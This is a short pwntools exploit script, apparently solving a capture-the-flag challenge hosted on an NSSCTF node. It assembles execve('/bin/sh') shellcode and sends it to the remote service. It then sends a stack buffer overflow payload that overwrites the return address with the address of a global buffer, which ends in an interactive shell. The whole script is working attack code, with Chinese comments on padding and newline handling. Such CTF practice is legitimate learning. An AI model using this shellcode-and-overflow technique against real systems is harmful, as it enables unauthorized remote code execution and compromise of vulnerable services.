from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '29241')
_bin_sh = asm(shellcraft.sh())
# bin/sh + 0xA + 8 = 0x25
# payload1 = flat(_bin_sh.ljust(0x25, b'a'))
payload1 = "mov rbx, 0x68732f6e69622f; push rbx; push rsp; pop rdi; xor esi, esi; xor edx, edx; push 0x3b; pop rax; syscall"
# sendline()有'\n', 并且会残留到 stdin 缓冲区
payload1 = asm(payload1)
p.send(payload1)

ret = 0x000000000040074F
name = 0x00000000006010A0

payload2 = flat(b'a' * (0xA + 8), p64(name), p64(ret))
p.sendline(payload2)
p.interactive()